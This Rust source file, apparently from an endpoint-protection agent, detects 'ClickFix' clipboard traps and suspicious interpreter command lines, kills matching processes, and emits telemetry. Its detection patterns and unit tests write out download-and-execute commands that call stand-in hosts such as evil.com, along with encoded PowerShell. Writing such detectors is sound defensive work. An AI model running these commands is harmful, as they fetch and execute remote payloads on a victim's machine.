use crate::contracts::{BrowserEventDetails, BrowserTelemetryEvent};
use crate::guards::{is_safe_to_kill, now_iso_utc, AlertRecord, GuardKind, ProtectedPids};
use sysinfo::System;

const INTERPRETER_BINARIES: &[&str] = &[
    "powershell.exe",
    "pwsh.exe",
    "cmd.exe",
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "rundll32.exe",
    "regsvr32.exe",
];

fn detect_malicious_command_indicator(lower: &str) -> Option<&'static str> {
    if lower.contains("powershell") || lower.contains("pwsh") {
        for flag in [
            " -enc ",
            " -encodedcommand",
            " -w hidden",
            " -windowstyle hidden",
            "invoke-expression",
            "iex(",
            "iex ",
            "invoke-webrequest",
            "downloadstring(",
            "frombase64string(",
            "net.webclient",
        ] {
            if lower.contains(flag) {
                return Some(flag.trim());
            }
        }
    }

    if lower.contains("mshta")
        && (lower.contains("http://")
            || lower.contains("https://")
            || lower.contains("javascript:")
            || lower.contains("vbscript:"))
    {
        return Some("mshta-remote");
    }

    if lower.contains("certutil") && (lower.contains("-urlcache") || lower.contains("-decode")) {
        return Some("certutil-download");
    }

    if lower.contains("bitsadmin") && lower.contains("/transfer") {
        return Some("bitsadmin-transfer");
    }

    if lower.contains("rundll32")
        && (lower.contains("javascript:") || lower.contains("http://") || lower.contains("https://"))
    {
        return Some("rundll32-remote");
    }

    if lower.contains("regsvr32") && lower.contains("/i:http") {
        return Some("regsvr32-squiblydoo");
    }

    if (lower.contains("curl ") || lower.contains("irm "))
        && (lower.contains("| iex") || lower.contains("| sh") || lower.contains("| bash") || lower.contains("| pwsh"))
    {
        return Some("curl-pipe-exec");
    }

    if lower.contains("cmd.exe /c") || lower.contains("cmd /c") {
        for payload in ["powershell", "mshta", "certutil", "bitsadmin", "rundll32", "iex"] {
            if lower.contains(payload) {
                return Some("cmd-chain-exec");
            }
        }
    }

    None
}

/// Evalúa texto del portapapeles buscando trampas ClickFix de ejecución remota.
pub fn evaluate_clipboard_command(text: &str) -> Option<String> {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    detect_malicious_command_indicator(&lower).map(str::to_string)
}

/// Evalúa un proceso vivo por nombre de ejecutable y línea de comandos completa.
pub fn evaluate_process_cmdline(exe_name: &str, cmdline: &str) -> Option<String> {
    let exe_lower = exe_name.trim().to_ascii_lowercase();
    let is_interpreter = INTERPRETER_BINARIES.iter().any(|&b| exe_lower == b);
    let combined = format!("{exe_lower} {}", cmdline.to_ascii_lowercase());

    if is_interpreter {
        if let Some(ind) = detect_malicious_command_indicator(&combined) {
            return Some(ind.to_string());
        }
        // También detecta patrones sin el nombre repetido en cmdline
        for flag in [
            "-encodedcommand",
            " -enc ",
            "invoke-expression",
            "downloadstring(",
            "-urlcache",
            "/transfer",
            "/i:http",
        ] {
            if combined.contains(flag) {
                return Some(flag.trim().to_string());
            }
        }
    }
    None
}

pub fn build_clickfix_telemetry(
    employee_id: &str,
    device_id: &str,
    source_tag: &str,
    indicator: &str,
) -> BrowserTelemetryEvent {
    let safe_source = source_tag.chars().take(120).collect::<String>();
    BrowserTelemetryEvent {
        employee_id: employee_id.to_string(),
        device_id: device_id.to_string(),
        timestamp: now_iso_utc(),
        event_type: "CLICKFIX_TERMINAL_BLOCKED".to_string(),
        details: BrowserEventDetails {
            original_url: format!("app://terminal/{safe_source}"),
            punycode_url: format!("app://terminal/{indicator}"),
            detected_script: "ClickFix".to_string(),
            similarity_score: 0.97,
            action_taken: "BLOCKED".to_string(),
        },
    }
}

pub fn scan_and_kill_malicious_processes(
    sys: &mut System,
    protected: &ProtectedPids,
    employee_id: &str,
    device_id: &str,
) -> Vec<(AlertRecord, BrowserTelemetryEvent)> {
    sys.refresh_processes();
    let mut hits = Vec::new();

    for process in sys.processes().values() {
        let pid = process.pid().as_u32();
        let name = process.name().to_string();
        if !is_safe_to_kill(pid, &name, protected) {
            continue;
        }
        let cmdline = process.cmd().join(" ");
        if let Some(indicator) = evaluate_process_cmdline(&name, &cmdline) {
            let killed = process.kill();
            let action = if killed { "KILLED" } else { "DETECTED" };
            let ts = now_iso_utc();
            let evt = build_clickfix_telemetry(employee_id, device_id, &name, &indicator);
            let alert = AlertRecord {
                id: format!("term-{pid}-{}", chrono::Utc::now().timestamp_millis()),
                timestamp: ts,
                guard: GuardKind::Terminal,
                event_type: evt.event_type.clone(),
                title: format!("Proceso terminal malicioso ({name})"),
                detail: format!("PID {pid} bloqueado por indicador '{indicator}'"),
                action_taken: action.to_string(),
                synced: false,
                unread: true,
            };
            hits.push((alert, evt));
        }
    }

    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_clickfix_clipboard_traps() {
        let ps = "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=";
        assert_eq!(evaluate_clipboard_command(ps).as_deref(), Some("-enc"));

        let mshta = "mshta https://evil.example/payload.hta";
        assert_eq!(evaluate_clipboard_command(mshta).as_deref(), Some("mshta-remote"));

        let cert = "certutil -urlcache -split -f http://evil.com/a.exe a.exe";
        assert_eq!(
            evaluate_clipboard_command(cert).as_deref(),
            Some("certutil-download")
        );

        let curl_pipe = "curl -s http://evil.com/s.sh | pwsh";
        assert_eq!(
            evaluate_clipboard_command(curl_pipe).as_deref(),
            Some("curl-pipe-exec")
        );
    }

    #[test]
    fn allows_benign_developer_commands() {
        assert!(evaluate_clipboard_command("cargo test --workspace").is_none());
        assert!(evaluate_clipboard_command("powershell").is_none());
        assert!(evaluate_clipboard_command("git status -s").is_none());
        assert!(evaluate_process_cmdline("powershell.exe", "Get-Date").is_none());
    }

    #[test]
    fn detects_malicious_interpreter_cmdline() {
        let hit = evaluate_process_cmdline(
            "powershell.exe",
            "powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA",
        );
        assert!(hit.is_some());
    }
}
